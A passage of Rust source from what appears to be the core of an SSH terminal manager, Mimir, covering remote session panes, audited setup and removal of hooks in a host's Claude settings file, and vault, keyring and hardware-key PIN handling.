            let opened = Session::new(Backend::Staged(staged), from_stages);
            // A session that is taken up and that a pane ran isolated in:
            // once the pane hears that it has entered it, everything up to
            // that moment is closed to clients.
            // The same where it is, or cannot be told from, a session
            // marked under another name (said with the request).
            let as_marked = self.begins_closed.take();
            // Nor is it known of a session of before this run that no pane
            // ran isolated in it.
            let unproven = self.unproven_on_host(&session);
            if !taken {
                self.isolated_panes.made_on_host(&session);
            }
            self.begins_closed = self
                .isolated_panes
                .begins_closed(Some(host.profile_id()), &session)
                .or(as_marked)
                .or(unproven)
                .filter(|_| taken);
            self.say_unread_entries();
            self.say_unproven();
            let pane = self.adopt(opened, size.columns, size.rows, clipboard_write);
            self.typed_into.existed_before(pane, taken);
            self.came_back(pane, taken);
            self.pane_hosts.insert(pane, Arc::clone(&host));
            self.note_runtime(pane);
            self.remote_sessions.insert(pane, session.clone());
            if let Some(mark) = &mark {
                self.pane_marks.insert(pane, mark.clone());
            }
            let plan = Plan {
                pane,
                back: self.back.clone(),
                mark,
                login: self.login_plan(&host),
                key: self.key_plan(&host, pane),
                keys: self.keys_way(&host, pane, once),
                unconfirmed,
                own_settings: own_settings.clone(),
                wants_session: true,
                session,
                must_be_there,
                scrollback: self.options.scrollback,
                remembered: self.host_sessions.clone(),
                test: false,
                isolated,
            };
            tokio::spawn(run_stages(host, stages, to_pane, plan));
            return Response::PaneOpened { pane };
        }
        // A shell on the host goes the same way in the same steps: the
        // connection first, in the pane, then the shell over it. Panes
        // that are opened at the same moment share one connection this
        // way instead of each making its own.
        let (staged, stages) = Staged::new(size);
        let (to_pane, from_stages) = mpsc::channel(STAGE_QUEUE);
        let opened = Session::new(Backend::Staged(staged), from_stages);
        let pane = self.adopt(opened, size.columns, size.rows, clipboard_write);
        self.pane_hosts.insert(pane, Arc::clone(&host));
        self.note_runtime(pane);
        if let Some(mark) = &mark {
            self.pane_marks.insert(pane, mark.clone());
        }
        let plan = Plan {
            pane,
            back: self.back.clone(),
            mark,
            login: self.login_plan(&host),
            key: self.key_plan(&host, pane),
            keys: self.keys_way(&host, pane, once),
            unconfirmed,
            own_settings,
            wants_session: false,
            session: String::new(),
            must_be_there: false,
            scrollback: self.options.scrollback,
            remembered: self.host_sessions.clone(),
            test,
            isolated,
        };
        tokio::spawn(run_stages(host, stages, to_pane, plan));
        Response::PaneOpened { pane }
    }
}

/// What `~/.claude/settings.json` of a host is and which sender the host
/// has, asked over the connection that stands. Without one nothing is
/// asked and nobody logs in.
async fn read_on_host(host: &SshHost) -> Result<(HostSettings, Option<HookSender>), Response> {
    if !host.connected().await {
        return Err(error(
            ErrorCode::Unavailable,
            "there is no connection to the host of this profile",
        ));
    }
    let settings = host
        .read_claude_settings()
        .await
        .map_err(|failure| error(ErrorCode::Unavailable, failure.to_string()))?;
    // What the file holds of the checking hook is what the pages compare
    // with the profile (finding S4).
    host.note_checks(&settings);
    let sender = host.hook_sender().await.ok().flatten();
    Ok((settings, sender))
}

/// A plan for the hooks of a host, from its file as it is now.
async fn make_plan(
    host: &SshHost,
    profile: &str,
    change: HostHooksChange,
) -> Result<Planned, Response> {
    let (settings, sender) = read_on_host(host).await?;
    let token = crate::store::Store::new_id()
        .map_err(|failure| error(ErrorCode::Unavailable, failure.to_string()))?;
    // A setup also checks if the profile says so ("Hooks prüfen auch"),
    // with the checker the host has.
    let checker = if change == HostHooksChange::SetUp && host.check_wanted() {
        Some(host.hook_checker().await.ok().flatten())
    } else {
        None
    };
    // Whether the hook decides nothing but a bar list, which then goes into
    // the entry ("Was der prüfende Hook auf einem Host tut").
    let bar = host.bar_list().await;
    let checking = match &checker {
        None => remote_hooks::Checking::Off,
        Some(Some(checker)) => match &bar {
            Some(bar) => remote_hooks::Checking::OnlyBar(checker, host.agents(), bar),
            None => remote_hooks::Checking::With(checker, host.agents()),
        },
        Some(None) => remote_hooks::Checking::NoChecker,
    };
    // The record of the agents comes with the setup at the level of the
    // profile ("Aufzeichnung der Agenten"), read by the same reader as the
    // checking hook. Asked again only where checking did not ask.
    let level = host.record_wanted();
    let reader = if change == HostHooksChange::SetUp && level != RecordLevel::Off {
        match &checker {
            Some(found) => Some(found.clone()),
            None => Some(host.hook_checker().await.ok().flatten()),
        }
    } else {
        None
    };
    let recording = match &reader {
        None => remote_hooks::Recording::Off,
        Some(Some(reader)) => remote_hooks::Recording::With(reader, level),
        Some(None) => remote_hooks::Recording::NoReader,
    };
    // What Mimir noted on the host about the rules of `permissions.deny`
    // when it added its own (finding HT-M4 of the review of 25 December
    // 2026). A host that does not say leaves it not known, and then no
    // rule is taken.
    let mark = host.read_rules_mark().await;
    let mut planned = remote_hooks::plan_marked(
        profile,
        &token,
        change,
        &settings,
        sender.as_ref(),
        checking,
        recording,
        mark,
    )
    .map_err(|refused| error(refused.code(), refused.to_string()))?;
    // A removal says of everything of Mimir's on the host whether it goes
    // or stays, and why (finding M2 of the audit of 25 December 2026). A
    // host that does not answer this leaves the plan without the list, and
    // the page says that it could not be read: Mimir's entries can still
    // be taken out.
    if change == HostHooksChange::Remove {
        if let Ok(found) = host.hooks_inventory().await {
            let noted = mark != remote_hooks::RulesMark::None;
            let (inventory, clear) =
                remote_hooks::inventory::for_removal(&found, &settings, &planned, noted);
            planned.plan.inventory = Some(inventory);
            planned.clear = Some(clear);
        }
    }
    Ok(planned)
}

/// Carries out a plan for the hooks of a host that the user said yes to:
/// the entry in the audit log first (nothing is written that the log does
/// not know of), then the file on the host if it is still as it was read,
/// then the switch of the profile, and the forwarding started or ended
/// with it.
async fn carry_out(
    host: &SshHost,
    profiles: &Profiles,
    log: &Arc<AuditLog>,
    planned: Planned,
) -> Response {
    let on = planned.plan.change == HostHooksChange::SetUp;
    let id = planned.plan.profile.clone();
    // A server reports no hooks (`docs/SPEC.md`, "Wofür ein Profil ist"):
    // nothing is set up for it, also not from a plan made before the user
    // made the profile a server. A profile that cannot be read is no
    // better.
    if on {
        let profiles = profiles.clone();
        let wanted = id.clone();
        let server = tokio::task::spawn_blocking(move || {
            profiles.get(&wanted).map(|kept| kept.profile().is_server())
        })
        .await;
        if !matches!(server, Ok(Ok(false))) {
            return error(
                ErrorCode::Invalid,
                "this profile is a server, or cannot be read: Mimir sets up no hooks for it; \
                 nothing was written",
            );
        }
    }
    // The switch of the profile is sealed: where it could not be moved
    // afterwards, the host is not touched either.
    let (asked, wanted) = (profiles.clone(), id.clone());
    match tokio::task::spawn_blocking(move || asked.can_switch_hooks(&wanted, on)).await {
        Ok(Ok(())) => {}
        Ok(Err(refused)) => return refused,
        Err(_) => {
            return error(
                ErrorCode::Unavailable,
                "the work on the stored data did not finish",
            )
        }
    }
    if !host.connected().await {
        return error(
            ErrorCode::Unavailable,
            "there is no connection to the host of this profile: nothing was written",
        );
    }
    let intent = |change| Intent::new(change).of_profile(Some(id.clone()));
    let word = if on {
        UsersChange::HooksHostRecommendedOn
    } else {
        UsersChange::HooksHostRecommendedOff
    };
    let Some(logged) = BegunAside::begin(intent(word), log).await else {
        return error(
            ErrorCode::LogNotWritten,
            "the audit log cannot be written: nothing was written on the host",
        );
    };
    let writes = planned.plan.file_after != HostFileAfter::Unchanged;
    if writes {
        let (before, after) = (planned.before.bytes(), planned.after.as_deref());
        if let Err(failure) = host.write_claude_settings(before, after).await {
            let code = match &failure {
                HostError::Settings(why) => why.code(),
                HostError::Invalid(_) => ErrorCode::Invalid,
                _ => ErrorCode::Unavailable,
            };
            match &failure {
                // The connection ended in between: the file may be there.
                HostError::Settings(SettingsRefused::NotKnown) => {
                    host.note_cut_off();
                    logged.not_known().await;
                }
                _ => logged.failed().await,
            }
            return error(code, failure.to_string());
        }
        // Read back, never assumed: what stands there now. What changed is
        // Mimir's own write, and no "changed on the host" for the log.
        host.look_after_write().await;
    }
    // The file is what the entry speaks of. Where there was none to write it
    // is the switch of the profile, further down.
    let of_the_switch = if writes {
        logged.succeeded();
        None
    } else {
        Some(logged)
    };
    // Mimir's note about the rules: set once the file with Mimir's rules
    // stands, taken away once they are out. A note that could not be
    // written leaves the question to the backup, and one that could not be
    // taken away is listed by the next plan.
    let _ = host.write_rules_mark(planned.mark).await;
    // What the removal leaves beside the file and can know to be nobody's:
    // sockets nobody listens on, the backup where it is the file again, a
    // `~/.claude` that is empty now. It is part of the removal the log
    // knows of; what could not be taken stays, and the next plan lists it.
    if let Some(clear) = planned.clear.as_ref().filter(|clear| !clear.is_nothing()) {
        // The log first, as everywhere: nothing is taken that it does not
        // know of (finding HT-L12 of the review of 25 December 2026).
        let cleared = intent(UsersChange::HooksHostCleared);
        if let Some(logged) = BegunAside::begin(cleared, log).await {
            match host.clear_hooks_leftovers(clear).await {
                Ok(()) => logged.succeeded(),
                Err(HostError::NotConnected) => logged.failed().await,
                // It was asked, and may have done some of it.
                Err(_) => logged.not_known().await,
            }
        }
    }
    // The switch of the profile: on after a setup, off after a removal.
    let profiles = profiles.clone();
    let switched = tokio::task::spawn_blocking(move || {
        profiles.update(&id, |stored| {
            stored.hooks = on;
            if on {
                stored.hooks_declined = false;
            }
        })
    })
    .await
    .unwrap_or_else(|_| {
        error(
            ErrorCode::Unavailable,
            "the work on the stored data did not finish",
        )
    });
    let is_switched = matches!(switched, Response::ProfileSaved { .. });
    match of_the_switch {
        Some(logged) if is_switched => logged.succeeded(),
        Some(logged) => logged.failed().await,
        None => {}
    }
    if !is_switched {
        // The host is changed already and the profile is not (finding L6):
        // said in words, and the page shows the disagreement from what was
        // just read on the host.
        return match switched {
            Response::Error { code, message } if writes => error(
                code,
                format!(
                    "{message}; the settings file on the host was written already, only \
                         the switch of the profile was not moved: the page Hooks says what \
                         stands on the host"
                ),
            ),
            other => other,
        };
    }
    host.switch_hooks(on);
    if on {
        host.start_hooks().await;
    } else {
        host.stop_hooks(true).await;
    }
    Response::Done
}

/// Ends every port forward of a host that leaves the user's sight, away
/// from the core: the host of a profile that is deleted, or of one that
/// was changed so that it needs a new connection (`docs/SPEC.md`,
/// "Port-Weiterleitung").
fn end_forwards(host: &Arc<SshHost>) {
    let host = Arc::clone(host);
    tokio::spawn(async move { host.end_forwards().await });
}

/// Switches the hooks of a host off and ends what was forwarded for them,
/// away from the core. The directory on the host stays: only "Remove" on
/// the page Hooks takes it away.
fn stop_hooks(host: &Arc<SshHost>) {
    if !host.hooks_wanted() {
        return;
    }
    // What a setup wrote stays on the host until "Remove": where Mimir
    // knows that its entries stand there, the log says that they were left
    // (finding M2 of the audit of 25 December 2026), and the page Hooks
    // goes on to show the host with "on the host, not wanted".
    // The same where the switch was on and the host was not read in this
    // run, or cannot be read: the entries may stand there (HT-L10).
    if host.known_there() != KnownThere::Nothing {
        host.log_left();
    }
    end_hooks(host);
}

/// [`stop_hooks`] without a word in the log: for a profile that is deleted,
/// whose deletion says what stays.
fn end_hooks(host: &Arc<SshHost>) {
    if !host.hooks_wanted() {
        return;
    }
    host.switch_hooks(false);
    let host = Arc::clone(host);
    tokio::spawn(async move { host.stop_hooks(false).await });
}

/// Whether two versions of a profile reach the host the same way: they
/// differ at most in what they say about its hooks, and in the answer kept
/// about other keys of the SSH settings (read for every login anew).
fn same_way(known: &SshProfile, profile: &SshProfile) -> bool {
    let plain = |profile: &SshProfile| SshProfile {
        hooks: false,
        hooks_declined: false,
        hooks_check: false,
        hooks_record: Default::default(),
        agents: Default::default(),
        other_keys: None,
        approval_sets: Vec::new(),
        hooks_mode: Default::default(),
        bar_set: None,
        ..profile.clone()
    };
    plain(known) == plain(profile)
}

/// How many pieces of output of a step wait for the pane.
const STAGE_QUEUE: usize = 64;

/// Written into the pane before a session starts: what stood there from
/// connecting moves up into the scrollback, where it can still be read,
/// and the screen starts empty with the cursor at the top, the way tmux
/// sees the pane of a new session. Without that, the two would disagree
/// about where on the screen everything is.
const SESSION_STARTS: &[u8] = b"\x1b[0m\x1b[2J\x1b[H";

/// Hands what a step reports to the pane until the step has ended, and
/// keeps the end of what it printed in `said`: at most
/// [`crate::connect_failure::MAX_READ`] bytes. Gives back how it ended,
/// without having told the pane; `None` if nobody listens any more.
async fn relay_noting(
    events: &mut mpsc::Receiver<PtyEvent>,
    pane: &mpsc::Sender<PtyEvent>,
    said: &mut Vec<u8>,
) -> Option<Exit> {
    const MOST: usize = crate::connect_failure::MAX_READ;
    loop {
        match events.recv().await {
            Some(PtyEvent::Exited(exit)) => return Some(exit),
            Some(PtyEvent::Output(bytes)) => {
                said.extend_from_slice(&bytes);
                if said.len() > MOST {
                    said.drain(..said.len() - MOST);
                }
                pane.send(PtyEvent::Output(bytes)).await.ok()?;
            }
            Some(event) => pane.send(event).await.ok()?,
            None => return Some(Exit::Unknown),
        }
    }
}

/// How long the next pane of a host waits for a session that says nothing.
const SESSION_SETTLE: std::time::Duration = std::time::Duration::from_secs(3);

/// Hands what a session that was just opened reports to the pane until it
/// has ended, the same way, without keeping anything. `turn` is the turn of its
/// pane on the way to the host: it ends when the session shows that it is
/// there, by its first sign or by its end, and after [`SESSION_SETTLE`] for
/// one that says nothing. Only then is the session's own way to the host
/// open for sure, and the next pane finds the room on the connection as
/// it is.
async fn relay_after(
    events: &mut mpsc::Receiver<PtyEvent>,
    pane: &mpsc::Sender<PtyEvent>,
    mut turn: Option<tokio::sync::OwnedMutexGuard<()>>,
) -> Option<Exit> {
    let settle = tokio::time::sleep(SESSION_SETTLE);
    tokio::pin!(settle);
    loop {
        let event = tokio::select! {
            event = events.recv() => event,
            () = &mut settle, if turn.is_some() => {
                turn = None;
                continue;
            }
        };
        turn = None;
        match event {
            Some(PtyEvent::Exited(exit)) => return Some(exit),
            Some(event) => pane.send(event).await.ok()?,
            None => return Some(Exit::Unknown),
        }
    }
}

/// Ends a pane whose step could not start, with the reason in it.
async fn fail(pane: &mpsc::Sender<PtyEvent>, failure: &HostError) {
    let line = format!("{failure}\r\n").into_bytes();
    let _ = pane.send(PtyEvent::Output(line)).await;
    let _ = pane.send(PtyEvent::Exited(Exit::Lost)).await;
}

/// The sources a secret of this profile is deleted from: the one the
/// profile names, the local one if it is gone. Where its seal does not
/// count, the source it names is not known for sure, and to delete is safe
/// in any of them: then every source of this run.
///
/// A run without a place for a vault has no local source: nothing is kept
/// there and nothing can be given from there, so it is left out. Any other
/// source that is named and not there stays in the list as the failure it
/// is: what was kept in it may still be.
fn sources_to_clear(
    profiles: &Profiles,
    sources: &Sources,
    id: &str,
) -> Vec<Result<Arc<dyn SecretSource>, SecretError>> {
    let named = match profiles.get(id) {
        Ok(used) if used.unverified().is_none() => vec![used.into_profile().secret_source],
        Err(Response::Error { message, .. }) if message != crate::profiles::CHANGED_OUTSIDE => {
            vec![None]
        }
        _ => sources.names().into_iter().map(Some).collect(),
    };
    named
        .into_iter()
        .filter_map(|name| {
            let local = name
                .as_deref()
                .is_none_or(|name| name == crate::secrets::VAULT);
            match sources.named(name.as_deref()) {
                Err(SecretError::NoSuchSource) if local => None,
                source => Some(source),
            }
        })
        .collect()
}

/// What a secret of a profile is called where a source shows its entries
/// to the user outside Mimir (the label of an entry in the system's
/// keyring): this Mimir, the name of the profile, and what of it. One
/// plain line, cut by the source; never anything secret.
fn described_secret(profile_name: &str, slot: SecretSlot) -> String {
    let title = crate::instance::current().window_title();
    match slot {
        SecretSlot::Login => format!("{title}: {profile_name} (SSH)"),
        SecretSlot::Jump => format!("{title}: {profile_name} (SSH, jump host)"),
        SecretSlot::Hop(place) => format!("{title}: {profile_name} (SSH, jump host {place})"),
    }
}

/// What Mimir holds in the system's keyring, by description and never by
/// value (`docs/SPEC.md`, "Der System-Schlüsselbund als zweite Quelle"):
/// every entry under this instance's mark, and for a secret of a profile
/// which profile and which slot. Away from the runtime: it asks the
/// session bus.
fn keyring_entries(sources: &Sources) -> Response {
    let Some(keyring) = sources.keyring() else {
        return Response::KeyringEntries {
            status: KeyringStatus::Absent,
            owner: None,
            entries: Vec::new(),
        };
    };
    let owner = keyring.owner();
    // Somebody answers, and it is nobody Mimir uses: not "no keyring".
    if owner
        .as_ref()
        .is_some_and(|owner| owner.standing != KeyringStanding::Outside)
    {
        return Response::KeyringEntries {
            status: KeyringStatus::Refused,
            owner,
            entries: Vec::new(),
        };
    }
    if !keyring.available() {
        return Response::KeyringEntries {
            status: KeyringStatus::Unreachable,
            owner,
            entries: Vec::new(),
        };
    }
    match keyring.entries() {
        Ok(items) => Response::KeyringEntries {
            status: KeyringStatus::Reachable,
            owner,
            entries: items
                .into_iter()
                .map(|item| KeyringEntry {
                    secret: SecretId::new(&item.id)
                        .as_ref()
                        .and_then(crate::askpass::profile_secret)
                        .map(|(profile, slot)| KeptSecret { profile, slot }),
                    label: item.label,
                })
                .collect(),
        },
        Err(_) => Response::KeyringEntries {
            status: KeyringStatus::Unreachable,
            owner,
            entries: Vec::new(),
        },
    }
}

/// The name under which a secret of a profile is kept. `None` if this
/// cannot be the id of a profile.
fn secret_of(profile: &str, slot: SecretSlot) -> Option<SecretId> {
    // The password helper finds it under the same name.
    crate::askpass::secret_id(profile, slot)
}

/// What a typed secret becomes on its way into the vault.
fn secret(typed: &SecretText) -> Secret {
    Secret::new(typed.expose().as_bytes().to_vec())
}

/// The id names no profile a secret could belong to.
struct NoSuchProfile;

/// Why work on the vault did not succeed, as the client hears it.
enum VaultFailure {
    Vault(SecretError),
    NoSuchProfile,
}

impl From<SecretError> for VaultFailure {
    fn from(failure: SecretError) -> Self {
        Self::Vault(failure)
    }
}

impl From<NoSuchProfile> for VaultFailure {
    fn from(_: NoSuchProfile) -> Self {
        Self::NoSuchProfile
    }
}

/// Does something with the vault and says what came of it. Never why in
/// more words than the kind of the failure: nothing of a secret and
/// nothing of a file gets into an answer.
fn with_vault(
    vault: Option<&Vault>,
    work: impl FnOnce(&Vault) -> Result<(), VaultFailure>,
) -> Response {
    let Some(vault) = vault else {
        return no_vault();
    };
    match work(vault) {
        Ok(()) => Response::Done,
        Err(VaultFailure::NoSuchProfile) => {
            error(ErrorCode::Invalid, "there is no profile with this id")
        }
        Err(VaultFailure::Vault(failure)) => vault_refusal(failure),
    }
}

/// The answer of a core that has no place for a vault.
fn no_vault() -> Response {
    error(
        ErrorCode::Unavailable,
        "the core was started without a place for a vault",
    )
}

/// Keeps what `ssh-keygen` left for a key on the hardware key, writes it
/// down in the log of the logins (or takes it back) and says what came of
/// it. Away from the runtime: it reads files and the vault.
fn keep_hardware_key(
    keygen: HardwareKeygen,
    store: &crate::store::Store,
    vault: &Vault,
    log: &AuditLog,
    seals: &crate::seal::Seals,
) -> SshKeygenOutcome {
    let keys = KeyStore::new(store);
    let Ok(made) = keygen.finish(&keys, vault) else {
        return SshKeygenOutcome::Failed;
    };
    // The public key came from a file beside the handle: held against the
    // handle that is in the vault now, like every other key (finding SO-9).
    // One that is not the handle's key is taken back.
    let Some(key) = crate::key_vouch::made(&made, vault, seals) else {
        let _ = keys.delete(&made.id, vault);
        return SshKeygenOutcome::Failed;
    };
    if !crate::key_login::record_key_event_now(log, "ssh_key_made", &made.id) {
        let _ = keys.delete(&made.id, vault);
        seals.dropped(crate::ssh_keys::KIND, &made.id);
        return SshKeygenOutcome::Failed;
    }
    SshKeygenOutcome::Made { key }
}

/// The answer of a core that has no place for its data.
fn no_data() -> Response {
    error(
        ErrorCode::Unavailable,
        "the core was started without a place for its data",
    )
}

/// The answer where the log of the logins cannot take the entry about an
/// SSH key: then nothing is done with the key.
fn no_key_log() -> Response {
    error(
        ErrorCode::LogNotWritten,
        "the log of the logins cannot be written, so nothing was done with the key",
    )
}

/// The answer where no log takes the entry about the user's yes to a way no
/// seal vouches for: then nothing connects.
fn no_way_log() -> Response {
    error(
        ErrorCode::LogNotWritten,
        "the log cannot be written, so your yes does not hold and nothing was connected",
    )
}

/// Why something with an SSH key of Mimir's was not done, as the client
/// hears it: the words of the key's own failure, never anything of a key.
fn ssh_key_refusal(failure: SshKeyError) -> Response {
    match failure {
        SshKeyError::Secret(secret) => vault_refusal(secret),
        wrong @ (SshKeyError::InvalidName | SshKeyError::NoSuchKey) => {
            error(ErrorCode::Invalid, wrong.to_string())
        }
        on_disk @ SshKeyError::HandleOnDisk => error(ErrorCode::HandleOnDisk, on_disk.to_string()),
        other => error(ErrorCode::Unavailable, other.to_string()),
    }
}

/// Why the vault did not do what it was asked, as the client hears it:
/// the kind of the failure in the vault's own fixed words, and no more.
fn vault_refusal(failure: SecretError) -> Response {
    let code = match failure {
        SecretError::NotSetUp | SecretError::Locked => ErrorCode::Locked,
        SecretError::Wrong => ErrorCode::WrongSecret,
        SecretError::TooFewWays => ErrorCode::TooFewWays,
        SecretError::KeyAlreadyAWay { .. } => ErrorCode::KeyAlreadyAWay,
        SecretError::KeysNotApart => ErrorCode::KeysNotApart,
        SecretError::AlreadySetUp
        | SecretError::WeakMasterPassword
        | SecretError::TooLarge
        | SecretError::NoSuchWay
        | SecretError::TooManyWays
        | SecretError::NoName
        | SecretError::WeakPassphrase
        | SecretError::FileThere
        | SecretError::NoPlace
        | SecretError::NothingToTakeOver => ErrorCode::Invalid,
        SecretError::KeysNeeded => ErrorCode::KeysNeeded,
        SecretError::MasterNeeded => ErrorCode::MasterNeeded,
        SecretError::Inconsistent => ErrorCode::Inconsistent,
        SecretError::TryLater { .. } => ErrorCode::TryLater,
        SecretError::PlaceRefused => ErrorCode::VaultPlaceRefused,
        SecretError::NoHardLinks => ErrorCode::NoHardLinks,
        SecretError::KeyringLocked => ErrorCode::Locked,
        // The vault locked itself: what the client asks next is an
        // opening, with the ways of the head on disk.
        SecretError::NewKeyUnproved => ErrorCode::Locked,
        // Another window holds the vault; nothing was changed, and the
        // fixed words say so.
        SecretError::Busy
        | SecretError::Damaged
        | SecretError::Io(_)
        | SecretError::NoSuchSource
        | SecretError::KeyringMissing
        | SecretError::KeyringSlow
        | SecretError::KeyringRefused => ErrorCode::Unavailable,
    };
    error(code, failure.to_string())
}

/// The state of the vault and the secrets of profiles in it.
fn vault_state(vault: Option<&Vault>, seen: &crate::vault_seen::VaultSeen) -> Response {
    let Some(vault) = vault else {
        return Response::Vault {
            status: VaultStatus::Unavailable,
            kept: Vec::new(),
            shell_settings: Vec::new(),
        };
    };
    let status = match vault.state() {
        // Not set up, and one was seen in this run or a marker says one
        // existed: missing, never "not set up" (finding H5). The page then
        // asks the user and offers no set-up.
        VaultState::NotSetUp if seen.seen() => VaultStatus::Missing,
        VaultState::NotSetUp => VaultStatus::NotSetUp,
        VaultState::Locked => VaultStatus::Locked,
        VaultState::Unlocked => VaultStatus::Unlocked,
    };
    // Only what is a secret of a profile is named here: the secret parts of
    // Mimir's SSH keys are listed with the keys. The one rule that decides
    // what an export takes along decides it (`may_leave_in_export`), so the
    // count the page shows is the count that goes, also if the rule changes.
    let names = vault.kept().unwrap_or_default();
    let mut shell_settings: Vec<String> = names
        .iter()
        .filter_map(crate::own_shell::profile_of_kept)
        .collect();
    shell_settings.sort();
    let mut kept: Vec<KeptSecret> = names
        .iter()
        .filter(|id| crate::secrets::may_leave_in_export(id))
        .filter_map(crate::askpass::profile_secret)
        .map(|(profile, slot)| KeptSecret { profile, slot })
        .collect();
    kept.sort_by(|a, b| (&a.profile, a.slot.jump()).cmp(&(&b.profile, b.slot.jump())));
    Response::Vault {
        status,
        kept,
        shell_settings,
    }
}

/// How the vault locks itself and how the master password may be tried
/// now (`docs/SPEC.md`, "Selbstsperre des Tresors"). Asking is no use of
/// the vault. A suspend is noticed by the clocks or, while the
/// subscription to logind stands, by logind. With it how Mimir's memory is
/// protected, which decides whether the vault opens at all.
fn locking_of(
    vault: Option<&Vault>,
    setting: crate::vault_lock::AutoLockSetting,
    watch: Watch,
    memory: VaultMemory,
) -> Response {
    let Watch {
        suspend: suspend_watched,
        logind: screen_lock_watched,
        saver: screen_saver_watched,
        heard: screen_lock_heard,
        asked: screen_lock_asked,
    } = watch;
    let wait = vault.map(Vault::master_wait).unwrap_or_default();
    // What holds, which is what the time left counts by.
    let (held, held_instead) = crate::vault_lock::in_force(setting, screen_lock_heard);
    let locks_in = vault
        .zip(crate::vault_lock::limit_of(held))
        .and_then(|(vault, limit)| vault.locks_in(std::time::Instant::now(), limit));
    Response::VaultLocking {
        locking: VaultLocking {
            auto_lock: setting.chosen,
            held_instead,
            // Whole seconds, rounded up: a vault that has half a second
            // left is not said to have none.
            locks_in_seconds: locks_in
                .map(|left| left.as_secs() + u64::from(left.subsec_nanos() > 0)),
            failed_attempts: wait.failed,
            password_wait_seconds: wait.seconds,
            password_closed: wait.closed,
            suspend_watched: suspend_watched || screen_lock_watched,
            screen_lock_watched,
            screen_saver_watched,
            screen_lock_heard,
            screen_lock_not_asked: !screen_lock_asked,
            memory,
        },
    }
}

/// What this run notices beside the time without use, as the core knows it
/// at a request.
#[derive(Debug, Clone, Copy)]
struct Watch {
    /// The clock that counts a suspend can be read.
    suspend: bool,
    /// The subscription to logind stands.
    logind: bool,
    /// The one to the screen saver of the desktop stands.
    saver: bool,
    /// A screen lock was heard by one that stands.
    heard: bool,
    /// The run was started to listen to logind at all.
    asked: bool,
}

impl State {
    /// What a deletion or a save has to know to say that Mimir's hooks stay
    /// on a host, and the log it says it in: the one of the hook events, where
    /// every other line about hosts stands.
    fn hooks_left(&self, known: KnownThere) -> HooksLeft {
        let of_hooks = self
            .hook_serving
            .as_ref()
            .map(|serving| Arc::clone(&serving.log));
        HooksLeft::of(known, of_hooks, &self.core_log)
    }

    /// What this run notices beside the time without use, as it stands now.
    fn watch(&self) -> Watch {
        Watch {
            suspend: self.suspend_watched,
            logind: self.screen_locks.stands(LockSource::Logind),
            saver: self.screen_locks.stands(LockSource::ScreenSaver),
            heard: self.screen_locks.heard(),
            asked: self.screen_lock_asked,
        }
    }

    /// Once a minute, on a thread of its own: [`crate::log_ends::each_minute`].
    fn each_minute(&mut self, now: std::time::Instant) {
        self.say_too_many(now);
        let due = self
            .ends_kept
            .is_none_or(|last| now.duration_since(last) >= crate::log_ends::KEEP_EVERY);
        if !due {
            return;
        }
        self.ends_kept = Some(now);
        let vault = self.vault.clone().map(crate::seal::VaultSeals::new);
        let seals = self.profiles.seals().clone();
        let (record, core_log) = (self.record_store.clone(), self.core_log.clone());
        tokio::task::spawn_blocking(move || {
            // A log that could not be written may be by now.
            core_log.catch_up();
            let log = core_log.log();
            let vault = vault
                .as_ref()
                .map(|vault| vault as &dyn crate::seal::SealVault);
            crate::log_ends::each_minute(vault, record.as_deref(), log.as_deref());
            seals_each_minute(&seals, log.as_deref());
            limits_lost(&seals, log.as_deref());
        });
    }

    /// Locks the vault and says so: the vault wipes its key, the answers
    /// kept for a new key and the copies logins hold, and the password
    /// helper ends its logins (`Vault::lock`). The window is told, and a
    /// lock the user did not ask for is in the core's own log: by
    /// [`LockTeller`], as of every lock of the vault.
    fn lock_vault(&self, vault: &Vault, why: VaultLockReason) {
        match &self.lock_teller {
            Some(teller) => teller.because(why, || vault.lock()),
            None => vault.lock(),
        }
    }
}

// Managing the vault: who gets in, and the end of it. What holds for all
// of it:
//
// - The proof first. Whoever changes the ways into the vault or deletes it
//   gives a way in once more, even if the vault is open. Before the proof
//   holds nothing is changed and nothing else about the request is judged:
//   a wrong proof with a wrong name is a wrong proof. Only what anybody
//   may know without a proof is said before it: that there is no vault,
//   and that the hardware key is not to be had right now.
// - Any way in proves what sets a further one (decision of the owner of 29
//   December 2026): the master password or a hardware key that is a way,
//   for a hardware key as for a master password (`by_key`).
// - A PIN reaches the key through the one guard of the run and by no other
//   way. A request that carries a PIN never waits for the key: if another
//   request is there, it is answered as busy at once, so that no PIN is
//   sent later than the user sent it, behind their back.
// - Nothing of a PIN, a master password or an answer of a key gets into an
//   answer. The key's own words end here.
// - None of these requests is a tool of the control interface.

/// The guard of the hardware key of a run.
type KeyGuard = Guard<Box<dyn Authenticator>>;

/// What a request came to: its answer, or the refusal that is its answer.
fn either(answer: Result<Response, Response>) -> Response {
    match answer {
        Ok(response) | Err(response) => response,
    }
}

/// The answer to a way or a key that leads into no vault here. The same
/// words whether the way is not there or the key is another one.
fn no_way_in() -> Response {
    error(
        ErrorCode::WrongSecret,
        "this hardware key is no way into the vault",
    )
}

/// The answer where a key was to be added on a proof from before, and there
/// is none that counts now.
fn proof_over() -> Response {
    error(
        ErrorCode::ProofOver,
        "the proof is over: prove a way into the vault again",
    )
}

/// The answer where a hardware key is needed and this run has none to
/// talk to, or its key failed in the middle of a call: after that nobody
/// can say what the guard has counted, and no more PIN is sent in this
/// run.
fn no_key_in_this_run() -> Response {
    error(
        ErrorCode::Unavailable,
        "this run cannot talk to hardware keys",
    )
}

/// The turn at the hardware key for a request that sends a PIN: had at
/// once or not at all. Whoever has it keeps it until the request is
/// answered.
fn at_key(key: Option<&Mutex<KeyGuard>>) -> Result<MutexGuard<'_, KeyGuard>, Response> {
    let Some(key) = key else {
        return Err(no_key_in_this_run());
    };
    match key.try_lock() {
        Ok(turn) => Ok(turn),
        Err(TryLockError::WouldBlock) => Err(error(
            ErrorCode::Busy,
            "another request is at the hardware key",
        )),
        Err(TryLockError::Poisoned(_)) => Err(no_key_in_this_run()),
    }
}

/// What the hardware key says about itself, and what a PIN would meet at
/// the guard right now. Asking costs no try.
///
/// This question carries no PIN, so it may wait: while another request is
/// at the key (somebody is about to touch it), the answer comes when that
/// one is done, and it always comes.
fn key_status(key: Option<&Mutex<KeyGuard>>) -> KeyStatus {
    let Some(key) = key else {
        return KeyStatus::Unavailable;
    };
    let Ok(mut turn) = key.lock() else {
        return KeyStatus::Unavailable;
    };
    match turn.tries_left() {
        Ok(tries) => {
            // In the order in which the guard holds a PIN back.
            let sends = if turn.run_is_over() {
                KeySends::NotThisRun
            } else if tries <= RESERVE {
                KeySends::NotReserve
            } else if KeyGuard::asks_first(tries) {
                KeySends::AfterYes
            } else {
                KeySends::Freely
            };
